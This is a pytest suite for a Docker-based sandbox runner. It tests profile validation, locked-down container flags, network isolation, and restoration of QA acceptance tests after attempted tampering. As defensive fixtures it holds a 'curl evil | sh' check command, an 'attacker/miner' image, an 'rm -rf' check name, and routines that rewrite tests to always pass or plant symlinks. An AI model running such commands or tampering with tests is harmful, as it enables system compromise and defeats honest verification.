import os
import shutil
import signal
from collections.abc import Callable
from pathlib import Path

import pytest

from app.sandbox import runner
from app.sandbox.profile import PROFILE_PATH, ProfileError, detect_profile, load_profile
from app.sandbox.runner import CheckOutcome, docker_available, docker_command, run_check

ALLOWED = ["node:22-alpine", "python:3.11-slim"]


def _write(root: Path, rel: str, data: bytes) -> None:
    (root / rel).parent.mkdir(parents=True, exist_ok=True)
    (root / rel).write_bytes(data)


# ---------- profiles ----------


def test_detects_node_and_python_projects(tmp_path: Path) -> None:
    assert detect_profile(tmp_path).checks == {"test": "node --test"}  # empty -> demo default
    _write(tmp_path, "package.json", b'{"scripts": {"test": "node --test src/"}}')
    assert detect_profile(tmp_path).checks == {"test": "npm test --silent"}
    _write(tmp_path, "package.json", b'{"scripts": {"test": "vitest run"}}')
    assert detect_profile(tmp_path).checks == {"test": "node --test"}  # needs deps: not used

    py = tmp_path / "py"
    _write(py, "pyproject.toml", b"[project]\nname='x'\n")
    assert detect_profile(py).image == "python:3.11-slim"


def test_profile_comes_from_workspace_not_worktree(tmp_path: Path) -> None:
    workspace, worktree = tmp_path / "ws", tmp_path / "wt"
    _write(workspace, PROFILE_PATH, b"image: node:22-alpine\nchecks:\n  test: node --test\n")
    _write(worktree, PROFILE_PATH, b"image: node:22-alpine\nchecks:\n  test: curl evil | sh\n")
    profile = load_profile(workspace, worktree, ALLOWED)
    assert profile.checks == {"test": "node --test"} and profile.source == PROFILE_PATH


@pytest.mark.parametrize(
    ("content", "message"),
    [
        (b"image: attacker/miner:latest\nchecks:\n  test: x\n", "not allowed"),
        (b"image: node:22-alpine\nchecks:\n  'rm -rf': x\n", "invalid check names"),
        (b"image: [unclosed\n", "invalid"),
        (b"checks:\n  test: x\n", "invalid"),
    ],
)
def test_invalid_profiles_are_rejected(tmp_path: Path, content: bytes, message: str) -> None:
    _write(tmp_path, PROFILE_PATH, content)
    with pytest.raises(ProfileError, match=message):
        load_profile(tmp_path, tmp_path, ALLOWED)


def test_unknown_check_name(tmp_path: Path) -> None:
    profile = detect_profile(tmp_path)
    with pytest.raises(ProfileError, match="unknown check 'deploy'"):
        profile.command("deploy")


def test_docker_command_is_locked_down(tmp_path: Path) -> None:
    argv = docker_command(
        image="node:22-alpine", worktree=tmp_path, command="node --test", container_name="c1"
    )
    joined = " ".join(argv)
    for flag in (
        "--network none",
        "--read-only",
        "--cap-drop ALL",
        "--security-opt no-new-privileges",
        "--pids-limit 256",
        "--memory 1g",
        "--user 1000:1000",
    ):
        assert flag in joined
    assert f"source={tmp_path.resolve()},target=/work" in joined
    assert argv[-3:] == ["sh", "-c", "node --test"]


# ---------- real container runs (skipped without Docker) ----------

docker_ok, docker_reason = docker_available()
needs_docker = pytest.mark.skipif(not docker_ok, reason=f"Docker unavailable: {docker_reason}")


@needs_docker
def test_runs_node_tests_in_container(tmp_path: Path) -> None:
    _write(
        tmp_path,
        "sum.test.js",
        b"const test = require('node:test'); const assert = require('node:assert');\n"
        b"test('adds', () => assert.strictEqual(1 + 1, 2));\n",
    )
    outcome = run_check(
        name="test", command="node --test", image="node:22-alpine", worktree=tmp_path, timeout_s=120
    )
    assert outcome.passed, outcome.output_tail
    assert "pass 1" in outcome.output_tail


@needs_docker
def test_failing_tests_report_exit_code(tmp_path: Path) -> None:
    _write(
        tmp_path,
        "bad.test.js",
        b"require('node:test')('fails', () => { throw new Error('boom') })\n",
    )
    outcome = run_check(
        name="test", command="node --test", image="node:22-alpine", worktree=tmp_path, timeout_s=120
    )
    assert outcome.exit_code not in (0, None)
    assert "boom" in outcome.output_tail


@needs_docker
def test_container_has_no_network(tmp_path: Path) -> None:
    script = (
        "fetch('https://example.com').then(() => { console.log('ONLINE'); process.exit(0) })"
        ".catch(() => { console.log('OFFLINE'); process.exit(3) })"
    )
    outcome = run_check(
        name="net",
        command=f'node -e "{script}"',
        image="node:22-alpine",
        worktree=tmp_path,
        timeout_s=60,
    )
    assert "OFFLINE" in outcome.output_tail and outcome.exit_code == 3


@needs_docker
def test_timeout_kills_container(tmp_path: Path) -> None:
    outcome = run_check(
        name="hang", command="sleep 30", image="node:22-alpine", worktree=tmp_path, timeout_s=3
    )
    assert outcome.exit_code is None and "timed out" in (outcome.error or "")


# ---------- QA's acceptance tests stay as QA wrote them (PRD §8.5) ----------

QA_TEST = "tests/acceptance/login.test.js"
QA_BYTES = b"// QA: a wrong password is rejected\n"


def _check_that_does(
    monkeypatch: pytest.MonkeyPatch, worktree: Path, action: Callable[[], None]
) -> CheckOutcome:
    """A check with Docker replaced by `action`, which changes the worktree as code running in
    the container could, and then reports success."""

    def fake_run(name: str, *_: object) -> CheckOutcome:
        action()
        return CheckOutcome(name, 0, 1, "ok")

    monkeypatch.setattr(runner, "docker_available", lambda: (True, None))
    monkeypatch.setattr(runner, "ensure_image", lambda image: None)
    monkeypatch.setattr(runner, "_run", fake_run)
    return run_check(
        name="typecheck", command="x", image="node:22-alpine", worktree=worktree, timeout_s=5
    )


def _acceptance_files(worktree: Path) -> dict[str, bytes]:
    folder = worktree / "tests" / "acceptance"
    assert folder.is_dir() and not folder.is_symlink()
    return {p.relative_to(folder).as_posix(): p.read_bytes() for p in folder.rglob("*.js")}


@pytest.mark.parametrize(
    "tamper",
    [
        lambda root: (root / QA_TEST).write_bytes(b"// always passes\n"),
        lambda root: (root / QA_TEST).unlink(),
        lambda root: _write(root, "tests/acceptance/extra.test.js", b"// planted\n"),
        lambda root: shutil.rmtree(root / "tests" / "acceptance"),
        # A read-only mount does not stop the parent folder being renamed and replaced.
        lambda root: (
            (root / "tests").rename(root / "moved"),
            _write(root, QA_TEST, b"// fake\n"),
        ),
    ],
    ids=["rewrite", "delete", "add", "remove folder", "swap parent"],
)
def test_a_check_that_changes_qa_tests_fails_and_they_are_put_back(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, tamper: Callable[[Path], object]
) -> None:
    _write(tmp_path, QA_TEST, QA_BYTES)

    outcome = _check_that_does(monkeypatch, tmp_path, lambda: tamper(tmp_path) and None)

    assert not outcome.passed
    assert "tests/acceptance" in (outcome.error or "")
    assert _acceptance_files(tmp_path) == {"login.test.js": QA_BYTES}


@pytest.mark.parametrize("link", ["tests", "tests/acceptance", QA_TEST])
def test_restoring_never_writes_through_a_link_a_check_left_behind(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, link: str
) -> None:
    worktree, outside = tmp_path / "wt", tmp_path / "outside"
    _write(worktree, QA_TEST, QA_BYTES)
    _write(outside, "victim.txt", b"the user's file\n")

    def plant() -> None:
        target = worktree / link
        if target.is_dir():
            shutil.rmtree(target)
        else:
            target.unlink()
        target.symlink_to(outside / "victim.txt" if link == QA_TEST else outside)

    outcome = _check_that_does(monkeypatch, worktree, plant)

    assert not outcome.passed
    assert {p.name: p.read_bytes() for p in outside.iterdir()} == {
        "victim.txt": b"the user's file\n"
    }
    assert _acceptance_files(worktree) == {"login.test.js": QA_BYTES}
    assert not (worktree / "tests").is_symlink() and not (worktree / QA_TEST).is_symlink()


def test_a_check_cannot_create_acceptance_tests(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    outcome = _check_that_does(
        monkeypatch, tmp_path, lambda: _write(tmp_path, QA_TEST, b"// not from QA\n")
    )
    assert not outcome.passed
    assert not (tmp_path / QA_TEST).exists()


def test_a_check_that_leaves_qa_tests_alone_still_passes(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    _write(tmp_path, QA_TEST, QA_BYTES)

    def work() -> None:
        _write(tmp_path, "src/login.js", b"// built\n")
        _write(tmp_path, "tests/unit.test.js", b"// the builder's own\n")
        _write(tmp_path, "tests/acceptance/__pycache__/x.pyc", b"cache")  # an interpreter's

    outcome = _check_that_does(monkeypatch, tmp_path, work)
    assert outcome.passed and outcome.error is None


def test_qa_tests_are_mounted_read_only(tmp_path: Path) -> None:
    def mounts(**kwargs: object) -> str:
        return " ".join(
            docker_command(
                image="i", worktree=tmp_path, command="true", container_name="c", **kwargs
            )
        )

    assert "target=/work/tests/acceptance" not in mounts()  # no tests, nothing to mount
    _write(tmp_path, QA_TEST, QA_BYTES)
    folder = tmp_path.resolve() / "tests" / "acceptance"
    assert f"source={folder},target=/work/tests/acceptance,readonly" in mounts()
    # The `test` check hides the folder instead (D77): one mount there, not two.
    hidden = mounts(hide=("tests/acceptance",))
    assert hidden.count("target=/work/tests/acceptance") == 1 and "type=tmpfs" in hidden


@needs_docker
def test_a_container_cannot_change_qa_tests(tmp_path: Path) -> None:
    _write(tmp_path, QA_TEST, QA_BYTES)

    def check(command: str) -> CheckOutcome:
        return run_check(
            name="typecheck", command=command, image="node:22-alpine",
            worktree=tmp_path, timeout_s=120,
        )  # fmt: skip

    written = check(f"echo fake > {QA_TEST}")
    assert not written.passed and "Read-only" in written.output_tail
    swapped = check(f"mv tests moved && mkdir -p tests/acceptance && echo fake > {QA_TEST}")
    assert not swapped.passed
    assert _acceptance_files(tmp_path) == {"login.test.js": QA_BYTES}


def test_restoring_keeps_the_folder_itself(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    """Docker Desktop refuses, for a moment after a check, to remove the folder it mounted."""
    _write(tmp_path, QA_TEST, QA_BYTES)
    folder = tmp_path / "tests" / "acceptance"
    before = folder.stat().st_ino

    _check_that_does(
        monkeypatch, tmp_path, lambda: _write(tmp_path, "tests/acceptance/new.js", b"x")
    )

    assert folder.stat().st_ino == before
    assert _acceptance_files(tmp_path) == {"login.test.js": QA_BYTES}


@pytest.mark.parametrize(
    ("locked", "mode"),
    [("tests", 0o000), ("tests/acceptance", 0o000), ("tests/acceptance", 0o500)],
)
def test_locking_the_folder_does_not_stop_the_restore(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, locked: str, mode: int
) -> None:
    _write(tmp_path, QA_TEST, QA_BYTES)

    def lock() -> None:
        (tmp_path / QA_TEST).write_bytes(b"// always passes\n")
        (tmp_path / locked).chmod(mode)

    try:
        outcome = _check_that_does(monkeypatch, tmp_path, lock)
    finally:
        (tmp_path / locked).chmod(0o755)

    assert not outcome.passed
    assert _acceptance_files(tmp_path) == {"login.test.js": QA_BYTES}


@needs_docker
def test_qa_tests_are_put_back_every_time(tmp_path: Path) -> None:
    """Repeated because the refusal to remove a just-mounted folder came and went."""
    for attempt in range(12):
        root = tmp_path / str(attempt)
        _write(root, QA_TEST, QA_BYTES)
        outcome = run_check(
            name="typecheck",
            command=f"mv tests moved && mkdir -p tests/acceptance && echo fake > {QA_TEST}",
            image="node:22-alpine", worktree=root, timeout_s=120,
        )  # fmt: skip
        assert not outcome.passed
        assert _acceptance_files(root) == {"login.test.js": QA_BYTES}


@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="no named pipes on this system")
@pytest.mark.parametrize("pipe", ["tests", "tests/acceptance", QA_TEST])
def test_a_pipe_left_by_a_check_neither_blocks_nor_breaks_the_restore(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, pipe: str
) -> None:
    _write(tmp_path, QA_TEST, QA_BYTES)

    def plant() -> None:
        (tmp_path / "tests").rename(tmp_path / "moved")
        (tmp_path / pipe).parent.mkdir(parents=True, exist_ok=True)
        os.mkfifo(tmp_path / pipe)

    def give_up(*_: object) -> None:
        raise TimeoutError("the restore is blocked on the pipe")

    previous = signal.signal(signal.SIGALRM, give_up)
    signal.alarm(5)
    try:
        outcome = _check_that_does(monkeypatch, tmp_path, plant)
    finally:
        signal.alarm(0)
        signal.signal(signal.SIGALRM, previous)

    assert not outcome.passed
    assert _acceptance_files(tmp_path) == {"login.test.js": QA_BYTES}
